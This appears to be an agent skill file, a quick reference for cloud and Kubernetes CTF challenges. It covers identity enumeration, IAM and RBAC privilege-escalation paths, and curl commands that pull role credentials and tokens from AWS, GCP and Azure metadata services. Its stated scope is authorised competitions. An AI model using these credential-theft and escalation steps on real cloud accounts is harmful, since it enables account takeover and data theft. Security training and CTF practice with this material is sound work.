---
name: ctf-cloud
description: Provides cloud security attack techniques for CTF challenges. Use when the target is AWS, GCP, Azure, Kubernetes, or a cloud-hosted service and the challenge involves IAM permissions, instance metadata (IMDSv1/v2), S3/GCS/Blob storage, serverless/Lambda, Kubernetes RBAC, cloud credential pivoting, or secrets in SSM/Secret Manager/Key Vault. Do not use it for pure web exploitation without a cloud control plane, binary exploitation, or reverse engineering.
license: MIT
compatibility: Requires filesystem-based agent (Claude Code or similar) with bash, Python 3, and internet access for tool installation.
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch
metadata:
  user-invocable: "false"
---

# CTF Cloud Security

Quick reference for cloud and Kubernetes CTF challenges. Start with identity and
permissions, then follow the shortest path to the flag-bearing secret.

## Prerequisites

Use the provider CLIs when available; they are the fastest way to enumerate.

```bash
# AWS CLI v2: https://docs.aws.amazon.com/cli/latest/userguide/getting-started-install.html
# Azure CLI: https://learn.microsoft.com/cli/azure/install-azure-cli
# Google Cloud CLI: https://cloud.google.com/sdk/docs/install
# kubectl: https://kubernetes.io/docs/tasks/tools/
aws sts get-caller-identity        # verify AWS credentials
az account show                    # verify Azure login
gcloud auth list                   # verify GCP login
kubectl config current-context     # verify Kubernetes context
```

Optional helpers:

```bash
# Official AWS SDK (valid PyPI package)
pip install boto3

# CloudFox (Go; install from its repository/release)
go install github.com/BishopFox/cloudfox@latest

# enumerate-iam and Pacu are scripts/repos, not PyPI packages
git clone https://github.com/andresriancho/enumerate-iam
git clone https://github.com/RhinoSecurityLabs/pacu
```

## Local Toolkit (ctf-tools)

If a self-contained toolkit exists at `ctf-tools/` next to the skill directories (bundled Python 3.13 for Windows plus pwntools, pycryptodome, z3-solver, sympy, gmpy2, py_ecc, angr, frida, qiling, requests, flask-unsign, sqlmap, ropper, ROPgadget, volatility3, yara-python, pefile, capstone, oletools, unicorn, scapy, Pillow, numpy, matplotlib, shodan, uncompyle6, lief, dnspython, dnslib, dissect.cobaltstrike, RsaCtfTool, ffuf, opencv-python-headless, zxing-cpp, dpkt, grpcio, selenium), prefer it over `pip install`:

```bash
source ctf-tools/activate.sh     # Git Bash
ctf-tools\activate.bat           # Windows cmd
```

Then `python` resolves to the bundled copy. When the skills are installed outside the repo (e.g. `~/.zcode/skills/`), activate from the Dorothy-Skill checkout that contains `ctf-tools/`. Run untrusted scripts with the bundled interpreter in isolated mode (`ctf-tools/python/python.exe -I script.py`).

## Core Rules

- **Authorized CTF scope only.** Credentials in a challenge are for the challenge
  account/project, never for real third-party infrastructure.
- **Read-only first.** Enumerate identity, policies, and secrets before creating,
  modifying, or deleting anything. Avoid destructive verbs (`delete`, `terminate`,
  `stop`, `destroy`) unless the challenge explicitly requires them.
- **Preserve evidence.** Record the exact command and output that produced each
  credential or flag candidate; do not invent, normalize, or truncate a flag.
- **Watch noise.** Cloud challenges often log calls or enforce rate limits; start
  with `sts`/`get-caller-identity`, permission listings, and targeted
  `get/list/describe` calls.
- **Clean up** resources you create (functions, users, roles, buckets) when safe
  to do so, but never delete pre-existing challenge artifacts.

## Triage Workflow

### 1. Fingerprint the provider and control plane

Look for provider clues before running anything:

| Clue | Provider |
| --- | --- |
| `AWS_ACCESS_KEY_ID`, `AWS_SESSION_TOKEN`, `~/.aws/credentials`, `amazonaws.com`, ARN `arn:aws:` | AWS |
| `GOOGLE_APPLICATION_CREDENTIALS`, `gcloud`, `*.googleapis.com`, `projects/*/serviceAccounts/*`, metadata host `metadata.google.internal` | GCP |
| `AZURE_CLIENT_ID`, `AZURE_TENANT_ID`, `AZURE_CLIENT_SECRET`, `*.azurewebsites.net`, `*.blob.core.windows.net`, `management.azure.com` | Azure |
| `KUBECONFIG`, `~/.kube/config`, `/var/run/secrets/kubernetes.io/serviceaccount/token`, `*.svc.cluster.local` | Kubernetes |
| `169.254.169.254`, `169.254.170.2`, `metadata.google.internal` | Cloud metadata service (SSRF/container credential pivot) |

Common entry points in challenges:

- **Credentials in environment/files**: env vars, `~/.aws/*`, `~/.config/gcloud/*`,
  `~/.azure/*`, `~/.kube/config`, `/var/run/secrets/...`, Terraform state, CI
  variables, Docker/Kubernetes manifests, source code config.
- **Access from a running workload**: EC2/GCE/VM managed identity, ECS task role,
  Lambda execution role, Kubernetes service account, GitHub Actions OIDC.
- **SSRF to metadata**: a web/container service can reach `169.254.169.254`
  (AWS/Azure) or `metadata.google.internal` (GCP). Check required headers and
  IMDSv2 enforcement.
- **Leaked tokens**: JWT/OAuth bearer tokens, AWS session tokens, GCP access
  tokens, Azure ARM tokens, Kubernetes service account JWTs.

### 2. Establish identity

```bash
# AWS
aws sts get-caller-identity
aws configure list
env | grep -E '^AWS_'

# GCP
gcloud auth list
gcloud config list
curl -s -H 'Metadata-Flavor: Google' \
  'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'

# Azure
az account show
env | grep -E '^AZURE_'
curl -s -H 'Metadata: true' \
  'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'

# Kubernetes (in-cluster)
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
kubectl auth can-i --list
```

### 3. Enumerate permissions and resources

```bash
# AWS
aws iam list-users
aws iam list-roles
aws iam list-attached-user-policies --user-name <user>
aws iam list-policies --scope Local
aws s3 ls
aws ssm describe-parameters
aws secretsmanager list-secrets
aws lambda list-functions
aws ec2 describe-instances --region <region>
aws logs describe-log-groups
aws cloudtrail lookup-events --max-results 20

# GCP
gcloud projects list
gcloud iam service-accounts list
gcloud storage ls
gcloud secrets list
gcloud functions list
gcloud compute instances list

# Azure
az resource list -o table
az role assignment list --all -o table
az keyvault list
az storage account list
az functionapp list

# Kubernetes
kubectl get namespaces
kubectl get pods,deployments,services --all-namespaces
kubectl get secrets --all-namespaces
kubectl get serviceaccounts --all-namespaces
kubectl get clusterrolebindings,rolebindings --all-namespaces -o wide
kubectl auth can-i --list --as=system:serviceaccount:<ns>:<sa>
```

Filter large listings with `-o json` + `jq` / Python and record only the fields
you need. Checks for identity policies use `aws iam simulate-principal-policy`
(AWS), `gcloud projects get-iam-policy` (GCP), `az role assignment list` (Azure).

### 4. Find the shortest path to the flag

High-value flag locations:

- **AWS**: SSM Parameter Store (`aws ssm get-parameters-by-path --path / --recursive --with-decryption`),
  Secrets Manager (`aws secretsmanager get-secret-value --secret-id <id>`),
  S3 objects (`aws s3 cp s3://bucket/key -`), Lambda environment
  (`aws lambda get-function-configuration --function-name <fn>`), EC2 user-data
  (`aws ec2 describe-instance-attribute --attribute userData`), ECR image layers,
  CloudWatch logs, KMS ciphertext (`aws kms decrypt`), IAM policy tags/metadata.
- **GCP**: Secret Manager (`gcloud secrets versions access latest --secret <name>`),
  GCS objects (`gcloud storage cp gs://bucket/object -`), service-account key
  JSON, compute metadata/startup-script, Cloud Functions env, project IAM policy,
  Cloud Logging entries.
- **Azure**: Key Vault secrets (`az keyvault secret list`, `az keyvault secret show`),
  Storage blobs/containers/SAS tokens, App Service/Function app settings
  (`az webapp config appsettings list`), VM user-data, Runbook/ARM template
  parameters, Log Analytics workspaces.
- **Kubernetes**: Secrets (base64 decode `kubectl get secret <name> -o jsonpath='{.data.*}' | base64 -d`),
  ConfigMaps, pod environment/volumes, service account tokens, annotation/Helm
  values, container image env, node metadata, cloud identity bound to the SA
  (IRSA / Workload Identity / Azure Workload Identity).

### 5. Privilege escalation primitives (high value)

| Provider | Primitive | What to check |
| --- | --- | --- |
| AWS | `iam:PassRole` + `lambda:CreateFunction`/`InvokeFunction` | Pass a privileged role to a function you control, exfiltrate its credentials/env |
| AWS | `iam:PassRole` + `ec2:RunInstances` | Launch an instance with a privileged instance profile; read user-data/IMDS |
| AWS | `sts:AssumeRole` chain | Role trust policy allows your role/user; `aws sts assume-role --role-arn ...` |
| AWS | IAM write (`CreatePolicyVersion`, `AttachUserPolicy`, `PutUserPolicy`, `UpdateAssumeRolePolicy`, `CreateAccessKey`) | Escalate your own or another principal's permissions |
| AWS | `ecs:RegisterTaskDefinition` + `UpdateService` | Pass execution/task role and command override to exfiltrate |
| AWS | `ssm:GetParameter`, `secretsmanager:GetSecretValue`, `kms:Decrypt`, `s3:GetObject` | Direct flag reads (no escalation needed) |
| GCP | `iam.serviceAccountTokenCreator` / `iam.serviceAccountUser` | Impersonate a service account: `gcloud auth print-access-token --impersonate-service-account=<sa>` |
| GCP | `resourcemanager.projects.setIamPolicy` | Grant yourself a role; requires project-level permission |
| GCP | metadata server from a workload | `service-accounts/<sa>/token` with `Metadata-Flavor: Google` |
| Azure | Managed identity + role assignment write / Contributor / Owner | Use ARM token to assign roles, read Key Vault, run commands |
| Azure | `Microsoft.KeyVault/vaults/accessPolicies/write` | Grant a principal access to Key Vault secrets |
| Azure | App Service / Function deployment credentials | Kudu/SCM API, app settings, zip deploy |
| Kubernetes | `get/list secrets`, `create pods`, `create pods/exec`, `create rolebindings`, `bind`, `escalate`, `impersonate`, `nodes/proxy` | Escalate to cluster-admin or read secrets across namespaces |
| Kubernetes | Privileged pod / hostPath / hostPID / docker.sock | Escape to node and read node kubelet/cloud metadata |

## Metadata Service Cheatsheet

| Provider | Endpoint | Header / token requirement |
| --- | --- | --- |
| AWS IMDSv1 | `http://169.254.169.254/latest/meta-data/` | None (if IMDSv1 enabled) |
| AWS IMDSv2 | PUT `http://169.254.169.254/latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds: 21600`, then GET with `X-aws-ec2-metadata-token: <token>` | Required when IMDSv1 disabled |
| AWS ECS | `http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI` | `Authorization: Bearer $AWS_CONTAINER_AUTHORIZATION_TOKEN` when set |
| GCP | `http://metadata.google.internal/computeMetadata/v1/` | `Metadata-Flavor: Google` (must be present) |
| Azure | `http://169.254.169.254/metadata/instance?api-version=2021-02-01` and `/metadata/identity/oauth2/token?...` | `Metadata: true` |

AWS role credentials from IMDS:

```bash
TOKEN=$(curl -s -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' \
  http://169.254.169.254/latest/api/token)
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE"
```

## Kubernetes Quick Checks

- Read in-cluster token/CA/namespace under
  `/var/run/secrets/kubernetes.io/serviceaccount/`.
- `kubectl auth can-i --list` shows verbs per resource for the current SA.
- Test escalation candidates explicitly:
  `kubectl auth can-i create pods`, `create pods/exec`, `get secrets`,
  `create rolebindings`, `escalate roles`, `bind clusterroles`,
  `impersonate users`, `get nodes/proxy`.
- Secrets are base64, not encrypted: `kubectl get secret <name> -o jsonpath='{.data.flag}' | base64 -d`.
- Check mounted service account tokens in pods, plus cloud identity binding
  (EKS IRSA annotation, GKE Workload Identity, AKS pod identity).
- Prefer existing pods/exec before creating privileged pods; creating pods may be
  noisy or forbidden by admission policy.

## Useful Tools

```bash
# Identity and permissions
aws sts get-caller-identity
aws iam simulate-principal-policy --policy-source-arn <arn> --action-names <action>
gcloud auth list
az account show

# Decode/parse
jq .                 # JSON pipelines
base64 -d            # Kubernetes secrets, encoded config

# Enumeration helpers (install/use from their repos)
cloudfox aws --profile <profile>    # after: go install github.com/BishopFox/cloudfox@latest
python3 enumerate-iam/enumerate-iam.py --access-key <key> --secret-key <secret>
```

## When to Pivot

- If the entry point is a web bug (SSRF, SQLi, XSS, admin bot, file upload) and cloud is only the reachable target, switch to `/ctf-web`.
- If you first need to recover credentials from a disk image, memory dump, PCAP, or logs, switch to `/ctf-forensics`.
- If the challenge turns on token/JWT verification, signature forgery, or key derivation, switch to `/ctf-crypto`.
- If exploitation requires binary memory corruption, container/kernel escape, or seccomp bypass beyond cloud IAM, switch to `/ctf-pwn`.

## Additional Resources

- [cloud.md](cloud.md) - Detailed cloud exploitation playbook: AWS IAM/PassRole/STS/S3/SSM/Secrets Manager, GCP metadata/impersonation/GCS/Secret Manager, Azure managed identity/ARM/Key Vault/App Service, Kubernetes RBAC escalation and container escape, metadata service commands, serverless/CI credential pivots, and flag verification checklist.
- [cloud-offense-playbooks.md](cloud-offense-playbooks.md) - Cloud/identity offense playbooks: credential discovery, AWS enumeration and privesc edges, GCP/Azure/Entra/M365 attacks, Kubernetes kubelet/etcd/container escape, AD/ADCS/BloodHound/Okta tradecraft, and validation/containment
